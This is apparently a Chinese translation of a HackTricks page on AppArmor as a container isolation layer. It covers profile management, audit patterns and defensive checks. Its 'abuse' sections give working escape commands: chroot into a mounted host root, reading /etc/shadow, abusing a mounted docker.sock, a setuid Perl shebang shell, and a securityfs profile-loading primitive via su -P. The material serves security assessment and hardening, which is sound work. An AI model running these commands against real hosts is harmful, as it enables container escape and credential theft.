# AppArmor

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概述

AppArmor 是一种**强制访问控制**系统，通过针对各个程序的配置文件实施限制。与严重依赖用户和组所有权的传统 DAC 检查不同，AppArmor 允许内核对附加到进程本身的策略进行强制执行。在容器环境中，这一点很重要，因为工作负载可能拥有足够的传统权限来尝试某项操作，但仍会因其 AppArmor 配置文件不允许相关路径、挂载、网络行为或能力使用而遭到拒绝。

最重要的概念是，AppArmor 是**基于路径**的。它通过路径规则而非像 SELinux 那样通过标签来判断文件系统访问。这让它易于上手且功能强大，但也意味着绑定挂载和替代路径布局需要格外留意。如果同一主机内容可通过不同路径访问，策略的实际效果可能与操作者最初的预期不同。

## <span class="translation-source-anchor" id="role-in-container-isolation"></span>在容器隔离中的作用

容器安全审查往往止步于能力和 seccomp，但完成这些检查后，AppArmor 仍然发挥着重要作用。设想一个权限过大的容器，或者一个出于运维需要而必须额外获得一项能力的工作负载。AppArmor 仍可限制文件访问、挂载行为、网络和执行模式，从而阻止明显的滥用路径。因此，仅仅为了“让应用正常运行”而禁用 AppArmor，可能会在不知不觉中把一个仅有风险的配置变成可被主动利用的配置。

## <span class="translation-source-anchor" id="lab"></span>实验

要检查主机上是否启用了 AppArmor，请使用：

```bash
aa-status 2>/dev/null || apparmor_status 2>/dev/null
cat /sys/module/apparmor/parameters/enabled 2>/dev/null
```

要查看当前容器进程运行时使用的安全上下文：

```bash
docker run --rm ubuntu:24.04 cat /proc/self/attr/current
docker run --rm --security-opt apparmor=unconfined ubuntu:24.04 cat /proc/self/attr/current
```

两者的区别很有启发性。在正常情况下，进程应显示一个 AppArmor 上下文，并与运行时所选的配置文件相关联。在未受限制的情况下，这一额外的限制层便不复存在。

你也可以检查 Docker 认为自己应用了什么配置：

```bash
docker inspect <container> | jq '.[0].AppArmorProfile'
```

## <span class="translation-source-anchor" id="runtime-usage"></span>运行时的使用

在主机支持的情况下，Docker 可以应用默认或自定义的 AppArmor 配置文件。在基于 AppArmor 的系统上，Podman 也可以与 AppArmor 集成；不过，在以 SELinux 为主的发行版中，通常是另一种 MAC 系统发挥主导作用。在实际支持 AppArmor 的节点上，Kubernetes 可以在工作负载级别应用 AppArmor 策略。LXC 及相关的 Ubuntu 系系统容器环境也广泛使用 AppArmor。

实际要点是，AppArmor 并非“Docker 功能”，而是一项主机内核功能，多个运行时都可以选择启用它。如果主机不支持 AppArmor，或者运行时被配置为不受限模式，那么所谓的保护实际上并不存在。

对于 Kubernetes，现代 API 是 `securityContext.appArmorProfile`。从 Kubernetes `v1.30` 开始，旧版 Beta AppArmor 注解已弃用。在受支持的主机上，`RuntimeDefault` 是默认配置文件，而 `Localhost` 指向必须已在节点上加载的配置文件。审查时这一点很重要，因为清单看起来可能已考虑 AppArmor，但实际上仍完全依赖节点端的支持和预加载的配置文件。<sup>[[1]](#references)</sup>

一个细微但实用的运维细节是，显式设置 `appArmorProfile.type: RuntimeDefault` 比直接省略该字段更严格。如果显式设置了该字段，而节点不支持 AppArmor，则准入应当失败。如果省略该字段，工作负载仍可能在不支持 AppArmor 的节点上运行，只是不会获得这一额外的限制层。从攻击者的角度看，这也是检查清单和节点实际状态的一个充分理由。<sup>[[1]](#references)</sup>

在支持 Docker 的 AppArmor 主机上，最广为人知的默认配置文件是 `docker-default`。该配置文件由 Moby 的 AppArmor 模板生成，这一点很重要，因为它解释了为什么某些基于能力的 PoC 在默认容器中仍会失败。概括来说，`docker-default` 允许常规网络操作，禁止写入 `/proc` 的许多部分，拒绝访问 `/sys` 中的敏感部分，阻止挂载操作，并限制 ptrace，避免它成为通用的主机探测手段。了解这一基线有助于区分“容器具有 `CAP_SYS_ADMIN`”和“容器实际上能利用这一能力对我关心的内核接口进行操作”。

## <span class="translation-source-anchor" id="profile-management"></span>配置文件管理

AppArmor 配置文件通常存放在 `/etc/apparmor.d/` 下。一种常见的命名约定是将可执行文件路径中的斜杠替换为点号。例如，针对 `/usr/bin/man` 的配置文件通常存放为 `/etc/apparmor.d/usr.bin.man`。无论是防御还是评估，这一点都很重要，因为知道活动配置文件的名称后，通常就能在主机上快速找到对应文件。

有用的主机端管理命令包括：

```bash
aa-status
aa-enforce
aa-complain
apparmor_parser
aa-genprof
aa-logprof
aa-mergeprof
```

这些命令之所以对容器安全参考资料很重要，是因为它们说明了配置文件如何实际构建、加载、切换到抱怨模式，以及在应用发生更改后进行修改。如果操作人员习惯在故障排查时将配置文件切换到抱怨模式，却忘了恢复强制执行，那么容器在文档中看似受到保护，实际运行时却可能宽松得多。

### <span class="translation-source-anchor" id="building-and-updating-profiles"></span>构建和更新配置文件

`aa-genprof` 可以观察应用程序的行为，并帮助以交互方式生成配置文件：

```bash
sudo aa-genprof /path/to/binary
/path/to/binary
```

`aa-easyprof` 可以生成模板配置文件，之后可使用 `apparmor_parser` 加载：

```bash
sudo aa-easyprof /path/to/binary
sudo apparmor_parser -a /etc/apparmor.d/path.to.binary
```

当二进制文件发生变化、策略需要更新时，`aa-logprof`可以重放日志中发现的拒绝操作，并帮助操作员判断是允许还是拒绝这些操作：

```bash
sudo aa-logprof
```

### <span class="translation-source-anchor" id="logs"></span>日志

AppArmor 拒绝操作通常可以通过`auditd`、syslog 或`aa-notify`等工具查看：

```bash
sudo aa-notify -s 1 -v
```

这在运维和攻击层面都很有用。防御者用它来完善配置文件。攻击者则用它来了解究竟是哪条路径或哪种操作被拒绝，以及 AppArmor 是否正是阻止攻击链的安全机制。

### <span class="translation-source-anchor" id="identifying-the-exact-profile-file"></span>确定确切的配置文件

运行时显示容器使用的特定 AppArmor 配置文件名称时，通常需要将该名称映射回磁盘上的配置文件：

```bash
docker inspect <container> | grep AppArmorProfile
find /etc/apparmor.d/ -maxdepth 1 -name '*<profile-name>*' 2>/dev/null
```

这在主机端审查期间尤其有用，因为它弥合了“容器显示其正在使用配置文件 `lowpriv` 运行”与“实际规则位于这个可供审计或重新加载的特定文件中”之间的差距。

### <span class="translation-source-anchor" id="high-signal-rules-to-audit"></span>需要审计的高信号规则

能够读取配置文件时，不要只看简单的`deny`行。几类规则会实质性地影响 AppArmor 防范容器逃逸尝试的效果：<sup>[[2]](#references)</sup>

- `ux` / `Ux`：以不受限状态执行目标二进制文件。如果允许通过`ux`执行可访问的辅助程序、shell 或解释器，通常应首先测试这一点。
- `px` / `Px` 和 `cx` / `Cx`：在执行时进行配置文件转换。这些规则并非天然有害，但值得审计，因为转换后可能进入权限宽泛得多的配置文件。
- `change_profile`：允许任务立即或在下次执行时切换到另一个已加载的配置文件。如果目标配置文件的限制更弱，这就可能成为逃离受限域的预设出口。
- `flags=(complain)`、`flags=(unconfined)` 或较新的`flags=(prompt)`：这些标志会影响你对配置文件的信任程度。`complain`只记录拒绝操作而不强制执行限制，`unconfined`会移除安全边界，而`prompt`依赖用户空间的决策流程，而不是完全由内核强制拒绝。
- `userns` 或`userns create,`：较新的 AppArmor 策略可以管控用户命名空间的创建。如果容器配置文件明确允许创建用户命名空间，那么即使平台将 AppArmor 作为强化安全策略的一部分，嵌套用户命名空间仍然可能被创建。

主机端实用 grep 命令：

```bash
grep -REn '(^|[[:space:]])(ux|Ux|px|Px|cx|Cx|pix|Pix|cix|Cix|pux|PUx|cux|CUx|change_profile|userns)\b|flags=\(.*(complain|unconfined|prompt).*\)' /etc/apparmor.d 2>/dev/null
```

这种审计通常比盯着数百条普通文件规则更有用。如果逃逸依赖于执行辅助程序、进入新的命名空间，或转换到限制更少的配置文件，答案通常藏在这些面向转换的规则中，而不是显眼的`deny /etc/shadow r`这类规则里。

## <span class="translation-source-anchor" id="misconfigurations"></span>配置错误

最明显的错误是`apparmor=unconfined`。管理员在调试应用时常会设置它，因为配置文件正确地阻止了某些危险或意外的操作。如果该标志在生产环境中仍然启用，整个 MAC 层实际上就被移除了。

另一个不易察觉的问题是，误以为绑定挂载没有危害，因为文件权限看起来正常。由于 AppArmor 基于路径进行控制，将主机路径暴露在其他挂载位置可能会与路径规则产生不良交互。第三个错误是忘记：如果主机内核实际上并未强制执行 AppArmor，那么配置文件中的名称几乎毫无意义。

## <span class="translation-source-anchor" id="abuse"></span>滥用

AppArmor 被移除后，先前受到限制的操作可能会突然成功：通过绑定挂载读取敏感路径，访问本应更难使用的 procfs 或 sysfs 部分， 如果 capabilities/seccomp 也允许，则执行与挂载相关的操作，或使用配置文件通常会拒绝的路径。AppArmor 往往是解释为什么基于能力的逃逸尝试“纸面上应该奏效”，但在实践中却失败的机制。移除 AppArmor，同样的尝试就可能开始奏效。

如果你怀疑 AppArmor 是阻止路径遍历、绑定挂载或基于挂载的滥用链的主要因素，通常第一步是比较启用和停用配置文件后可访问的内容。例如，如果容器内挂载了一个主机路径，先检查你能否遍历并读取该路径：

```bash
cat /proc/self/attr/current
find /host -maxdepth 2 -ls 2>/dev/null | head
find /host/etc -maxdepth 1 -type f 2>/dev/null | head
```

如果容器还拥有诸如 `CAP_SYS_ADMIN` 这样的危险能力，最实用的测试之一就是检查 AppArmor 是否在阻止挂载操作或访问敏感的内核文件系统：

```bash
capsh --print | grep cap_sys_admin
mount | head
mkdir -p /tmp/testmnt
mount -t proc proc /tmp/testmnt 2>/dev/null || echo "mount blocked"
mount -t tmpfs tmpfs /tmp/testmnt 2>/dev/null || echo "tmpfs blocked"
```

在主机路径已通过绑定挂载提供给容器的环境中，失去 AppArmor 保护还可能使只读的信息泄露问题变成直接访问主机文件：

```bash
ls -la /host/root 2>/dev/null
cat /host/etc/shadow 2>/dev/null | head
find /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
```

这些命令的重点并不是 AppArmor 单独造成了逃逸，而是移除 AppArmor 后，许多基于文件系统和挂载的滥用路径都能立即进行测试。

### <span class="translation-source-anchor" id="full-example-apparmor-disabled--host-root-mounted"></span>完整示例：停用 AppArmor + 挂载主机根目录

如果容器已将主机根目录绑定挂载到 `/host`，移除 AppArmor 就可能让原本受阻的文件系统滥用路径演变为彻底逃逸主机：

```bash
cat /proc/self/attr/current
ls -la /host
chroot /host /bin/bash 2>/dev/null || /host/bin/bash -p
```

一旦 shell 通过主机文件系统执行，工作负载实际上就已逃出容器边界：

```bash
id
hostname
cat /etc/shadow | head
```

### <span class="translation-source-anchor" id="full-example-apparmor-disabled--runtime-socket"></span>完整示例：停用 AppArmor + 运行时套接字

如果真正的屏障是 AppArmor 对运行时状态的限制，那么挂载一个套接字就足以实现彻底逃逸：

```bash
find /host/run /host/var/run -maxdepth 2 -name docker.sock 2>/dev/null
docker -H unix:///host/var/run/docker.sock run --rm -it -v /:/mnt ubuntu chroot /mnt bash 2>/dev/null
```

具体路径取决于挂载点，但结果相同：AppArmor 不再阻止对运行时 API 的访问，而运行时 API 可以启动一个危害主机的容器。

### <span class="translation-source-anchor" id="full-example-path-based-bind-mount-bypass"></span>完整示例：基于路径的绑定挂载绕过

由于 AppArmor 基于路径进行控制，保护 `/proc/**` 并不意味着当相同的主机 procfs 内容可通过其他路径访问时，也会自动受到保护：

```bash
mount | grep '/host/proc'
find /host/proc/sys -maxdepth 3 -type f 2>/dev/null | head -n 20
cat /host/proc/sys/kernel/core_pattern 2>/dev/null
```

影响取决于具体挂载的内容，以及备用路径是否也绕过了其他控制；但这一模式最清楚地说明，评估 AppArmor 时必须结合挂载布局，而不能孤立看待。

### <span class="translation-source-anchor" id="full-example-shebang-bypass"></span>完整示例：Shebang 绕过

AppArmor 可能会将配置文件附加到被执行的脚本路径，而不是脚本 shebang 指定的解释器。反过来，直接调用解释器则可能选用解释器自身的配置文件。一位 [AppArmor 维护者介绍了这种区别](https://bugs.launchpad.net/apparmor/+bug/1911431)。一个历史示例涉及这样一种脚本：其首行指向一个受限解释器：

```bash
cat <<'EOF' > /tmp/test.pl
#!/usr/bin/perl
use POSIX qw(setuid);
POSIX::setuid(0);
exec "/bin/sh";
EOF
chmod +x /tmp/test.pl
/tmp/test.pl
```

只有在解释器的文件能力能够生效，且脚本实际的 exec 附加规则允许该操作时，这个示例才有可能成立。检查已加载的策略和进程标签、能力边界集、`no_new_privs` 以及挂载的 `nosuid` 状态；仅凭配置文件名或 `cap_setuid+ep` 列表，无法证明权限转换确实可用。解释器链和替代执行路径应单独审查。

## <span class="translation-source-anchor" id="policy-control-files-as-a-privileged-write-primitive"></span>将策略控制文件用作特权写入原语

在受影响的 AppArmor 内核上，非特权用户可以打开 securityfs 的 `.load`、`.replace` 或 `.remove` 文件进行写入，但直接调用 `write()` 会失败，因为策略管理员权限是在写入时检查的。如果 setuid 辅助程序将该文件描述符继承为标准输出或标准错误，并写入攻击者可控的字节，内核看到的就是辅助程序的凭据。这使辅助程序成为策略数据的*特权写入者*，并不意味着调用者因此获得了通用的 root 权限。Qualys 演示了 `su -P` 如何通过其特权 PTY 路径，中继以同一用户身份运行的命令所输出的字节；此途径要求该用户账户已设置密码。请检查已安装内核和 `su` 是否已修复，不要把所有用户均可写的文件权限模式当作漏洞暴露的证据。<sup>[[3]](#references)[[4]](#references)</sup>

在使用受影响内核和辅助程序的一次性实验环境中，此操作会创建一个测试配置文件，然后将其删除。Shell 会在 `su` 写入之前打开每个控制文件；`stty raw` 可避免 PTY 中继更改编译后的配置文件字节。请勿对生产环境中的配置文件运行此测试。<sup>[[3]](#references)</sup>

```bash
printf '/usr/bin/true {\n}\n' > /tmp/ht-aa-probe
apparmor_parser -K -o /tmp/ht-aa-probe.pf /tmp/ht-aa-probe
su -P -c 'stty raw && cat /tmp/ht-aa-probe.pf' "$USER" > /sys/kernel/security/apparmor/.load
grep '/usr/bin/true ' /sys/kernel/security/apparmor/profiles
su -P -c 'stty raw && printf %s /usr/bin/true' "$USER" > /sys/kernel/security/apparmor/.remove
```

同一原语也可替换现有配置文件。例如，允许启动器使用 `userns` 的配置文件可以移除 AppArmor 对用户命名空间的限制，但不会授予主机 root 能力；实际的命名空间 sysctl 设置和其他控制仍然重要。它还可以移除目标进程的限制。请查看[内核暴露检查](../../../main-system-information/kernel-vulnerability-assessment.md)和[Linux 加固概述](../../../)，了解更广泛的 权限提升工作流程。<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>检查

这些检查旨在快速回答三个问题：主机是否启用了 AppArmor，当前进程是否受到限制，以及运行时是否确实为此容器应用了配置文件？

```bash
cat /proc/self/attr/current                         # Current AppArmor label for this process
aa-status 2>/dev/null                              # Host-wide AppArmor status and loaded/enforced profiles
docker inspect <container> | jq '.[0].AppArmorProfile'   # Profile the runtime says it applied
find /etc/apparmor.d -maxdepth 1 -type f 2>/dev/null | head -n 50   # Host-side profile inventory when visible
cat /sys/kernel/security/apparmor/profiles 2>/dev/null | sort | head -n 50   # Loaded profiles straight from securityfs
grep -REn '(^|[[:space:]])(ux|Ux|px|Px|cx|Cx|pix|Pix|cix|Cix|pux|PUx|cux|CUx|change_profile|userns)\b|flags=\(.*(complain|unconfined|prompt).*\)' /etc/apparmor.d 2>/dev/null
```

这里值得关注的是：

- 如果 `/proc/self/attr/current` 显示 `unconfined`，则该工作负载并未受到 AppArmor 限制的保护。
- 如果 `aa-status` 显示 AppArmor 已禁用或未加载，那么运行时配置中的任何配置文件名称基本上都只是表面功夫。
- 如果 `docker inspect` 显示 `unconfined` 或意料之外的自定义配置文件，通常这就是基于文件系统或挂载的滥用途径能够奏效的原因。
- 如果 `/sys/kernel/security/apparmor/profiles` 中没有预期的配置文件，仅靠运行时或编排器配置是不够的。
- 如果号称已加固的配置文件中包含 `ux`、宽泛的 `change_profile`、`userns` 或类似 `flags=(complain)` 的规则，那么实际的安全边界可能远比配置文件名称所暗示的脆弱。

如果容器因运维需要已拥有较高权限，保持 AppArmor 启用往往能决定这只是受控的例外，还是演变成范围更广的安全失陷。

## <span class="translation-source-anchor" id="runtime-defaults"></span>运行时默认设置

| 运行时 / 平台 | 默认状态 | 默认行为 | 常见的手动弱化方式 |
| --- | --- | --- | --- |
| Docker Engine | 在支持 AppArmor 的主机上默认启用 | 除非另行指定，否则使用 `docker-default` AppArmor 配置文件 | `--security-opt apparmor=unconfined`, `--security-opt apparmor=<profile>`, `--privileged` |
| Podman | 取决于主机 | 可通过 `--security-opt` 使用 AppArmor，但具体默认配置取决于主机/运行时，其通用性不如 Docker 文档所述的 `docker-default` 配置文件 | `--security-opt apparmor=unconfined`, `--security-opt apparmor=<profile>`, `--privileged` |
| Kubernetes | 有条件的默认设置 | 如果未指定 `appArmorProfile.type`，默认值为 `RuntimeDefault`，但仅当节点上启用了 AppArmor 时才会应用 | `securityContext.appArmorProfile.type: Unconfined`、配置较弱的 `securityContext.appArmorProfile.type: Localhost`，以及不支持 AppArmor 的节点 |
| Kubernetes 下的 containerd / CRI-O | 遵循节点/运行时的支持情况 | Kubernetes 支持的常见运行时支持 AppArmor，但实际强制执行仍取决于节点支持情况和工作负载设置 | 与 Kubernetes 行相同；直接配置运行时也可以完全跳过 AppArmor |

对于 AppArmor，最重要的变量往往是**主机**，而不仅仅是运行时。在清单中设置配置文件，并不会在未启用 AppArmor 的节点上实现限制。



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Kubernetes 安全上下文：AppArmor 配置文件字段和节点支持行为](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [2] [Ubuntu 24.04 `apparmor.d(5)` 手册页：执行转换、`change_profile`、`userns` 和配置文件标志](https://manpages.ubuntu.com/manpages/noble/en/man5/apparmor.d.5.html)
- [3] [Qualys CrackArmor 技术公告](https://cdn2.qualys.com/advisory/2026/03/10/crack-armor.txt)
- [4] [Ubuntu CrackArmor 漏洞知识库](https://ubuntu.com/security/vulnerabilities/crackarmor)
{{#include ../../../../banners/hacktricks-training.md}}
